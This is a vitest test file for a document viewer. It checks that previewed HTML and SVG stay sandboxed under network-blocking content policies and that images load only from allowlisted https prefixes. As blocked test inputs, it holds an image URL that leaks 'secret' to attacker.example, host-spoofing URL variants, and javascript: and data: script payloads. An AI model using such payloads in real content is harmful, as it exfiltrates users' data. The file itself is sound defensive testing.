/**
 * A previewed HTML page or SVG is written by a model, which may have been
 * steered by what it read: it renders in a sandbox, with no reach to the
 * network, and only a code document gets a preview at all.
 */

import { describe, expect, it, vi } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";

// The viewer's other views, which the preview does not use.
vi.mock("@/components/ui/ai-code-block", () => ({ CodeBlock: () => null }));
vi.mock("@/components/ui/ai-markdown", () => ({ Markdown: () => null }));

const {
  DocumentView,
  HtmlPreview,
  ImageView,
  PREVIEW_CSP,
  PREVIEW_FRAME_CSP,
  isLoadableImage,
  isPreviewableTitle,
  previewDocument,
} = await import("../base/ui/document-viewer/document-viewer");

describe("an image document", () => {
  const HOSTS = ["https://cdn.example.com/"];
  const draw = (content: string, imagePrefixes?: readonly string[]) =>
    renderToStaticMarkup(
      <ImageView
        content={content}
        title="chart"
        imagePrefixes={imagePrefixes}
      />
    );

  it("draws an image that is its own data, wherever the app is", () => {
    for (const content of [
      "data:image/png;base64,iVBORw0KGgo=",
      "data:image/svg+xml;utf8,<svg/>",
      "blob:https://app.example.com/5f0c",
    ]) {
      expect(draw(content), content).toContain("<img");
    }
  });

  it("fetches nothing for an address no host list names, and shows the address instead", () => {
    const html = draw("https://attacker.example/p.png?d=secret");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("src=");
    expect(html).toContain("https://attacker.example/p.png?d=secret");
  });

  it("draws an address under a prefix the app named, and only under one", () => {
    expect(draw("https://cdn.example.com/a.png", HOSTS)).toContain(
      'src="https://cdn.example.com/a.png"'
    );
    for (const content of [
      "https://cdn.example.com.attacker.example/a.png",
      "https://attacker.example/https://cdn.example.com/a.png",
      "http://cdn.example.com/a.png",
      " https://cdn.example.com/a.png",
      "//cdn.example.com/a.png",
      "/relative.png",
      "javascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
    ]) {
      expect(isLoadableImage(content, HOSTS), content).toBe(false);
      expect(draw(content, HOSTS), content).not.toContain("<img");
    }
  });

  it("takes no prefix that is not an https address", () => {
    for (const prefix of ["", "https://", "http://cdn.example.com/", "/"]) {
      expect(
        isLoadableImage("https://cdn.example.com/a.png", [prefix]),
        prefix
      ).toBe(false);
    }
  });

  it("passes the host list through the kind switch", () => {
    const html = renderToStaticMarkup(
      <DocumentView
        kind="image"
        title="chart"
        content="https://cdn.example.com/a.png"
        imagePrefixes={HOSTS}
      />
    );
    expect(html).toContain("<img");
    expect(
      renderToStaticMarkup(
        <DocumentView
          kind="image"
          title="chart"
          content="https://cdn.example.com/a.png"
        />
      )
    ).not.toContain("<img");
  });
});

describe("HtmlPreview", () => {
  const html = renderToStaticMarkup(
    <HtmlPreview
      content={'<img src="https://attacker.example/p?d=secret">'}
      title="page.html"
    />
  );

  it("runs scripts only in an opaque origin", () => {
    expect(html).toContain('sandbox="allow-scripts"');
    expect(html).not.toContain("allow-same-origin");
  });

  it("puts the page under a policy that reaches no server", () => {
    expect(html).toContain("Content-Security-Policy");
    expect(PREVIEW_CSP).toContain("default-src 'none'");
    expect(PREVIEW_CSP).toMatch(/img-src data: blob:(;|$)/);
    expect(PREVIEW_CSP).not.toMatch(/https?:|\*/);
  });
});

describe("the preview's two frames", () => {
  /** The `srcdoc` of the first frame in `html`, as the browser reads it. */
  const srcdocOf = (html: string): string => {
    const raw = /<iframe[^>]*\ssrcdoc="([^"]*)"/.exec(html)?.[1];
    if (raw === undefined) throw new Error("no frame with a srcdoc");
    return raw
      .replace(/&quot;/g, '"')
      .replace(/&#x27;/g, "'")
      .replace(/&lt;/g, "<")
      .replace(/&gt;/g, ">")
      .replace(/&amp;/g, "&");
  };
  const page = '<p title="a&amp;b">it\'s "quoted" &lt;b&gt;</p>';
  const outer = previewDocument(page, 'A "page" & <more>');
  const inner = srcdocOf(outer);

  it("holds the page in an inner frame, so the frame around it decides where that frame may go", () => {
    expect(outer).not.toContain(page);
    expect(inner).toContain(page);
    expect(outer.match(/<iframe/g)).toHaveLength(1);
    expect(inner).not.toContain("<iframe");
  });

  it("lets the outer frame load no frame from anywhere", () => {
    const policy =
      /http-equiv="Content-Security-Policy" content="([^"]*)"/.exec(outer)?.[1];
    expect(policy).toBe(PREVIEW_FRAME_CSP);
    expect(PREVIEW_FRAME_CSP).toMatch(/(^|; )frame-src 'none'(;|$)/);
    expect(PREVIEW_FRAME_CSP).toMatch(/(^|; )child-src 'none'(;|$)/);
    expect(PREVIEW_FRAME_CSP).toContain("default-src 'none'");
    expect(PREVIEW_FRAME_CSP).not.toMatch(/https?:|\*/);
  });

  it("lets the outer frame run inline scripts, which the inner frame inherits the right to", () => {
    // A `srcdoc` frame is also held to the policy of the document
    // around it: without this the page's own scripts would not run.
    expect(PREVIEW_FRAME_CSP).toMatch(/(^|; )script-src 'unsafe-inline'(;|$)/);
  });

  it("sandboxes both frames with scripts and nothing else", () => {
    expect(outer).toMatch(/<iframe sandbox="allow-scripts" /);
    expect(outer).not.toContain("allow-same-origin");
    expect(outer).not.toContain("allow-top-navigation");
  });

  it("keeps the page under its own policy, unchanged by the quoting", () => {
    expect(inner).toContain(
      `<meta http-equiv="Content-Security-Policy" content="${PREVIEW_CSP}">`
    );
    expect(inner.endsWith(page)).toBe(true);
  });

  it("names the inner frame with the document's title, escaped", () => {
    expect(outer).toContain('title="A &quot;page&quot; &amp; &lt;more&gt;"');
  });

  it("is what HtmlPreview puts in its one sandboxed frame", () => {
    const html = renderToStaticMarkup(
      <HtmlPreview content={page} title="page.html" />
    );
    expect(html.match(/<iframe/g)).toHaveLength(1);
    expect(html).toMatch(/<iframe[^>]*sandbox="allow-scripts"/);
    expect(srcdocOf(html.replace(/srcDoc=/i, "srcdoc="))).toBe(
      previewDocument(page, "page.html")
    );
  });
});

describe("isPreviewableTitle", () => {
  it("names the extensions with a rendered form", () => {
    expect(isPreviewableTitle("page.html")).toBe(true);
    expect(isPreviewableTitle("logo.SVG")).toBe(true);
    expect(isPreviewableTitle("notes.md")).toBe(false);
  });
});
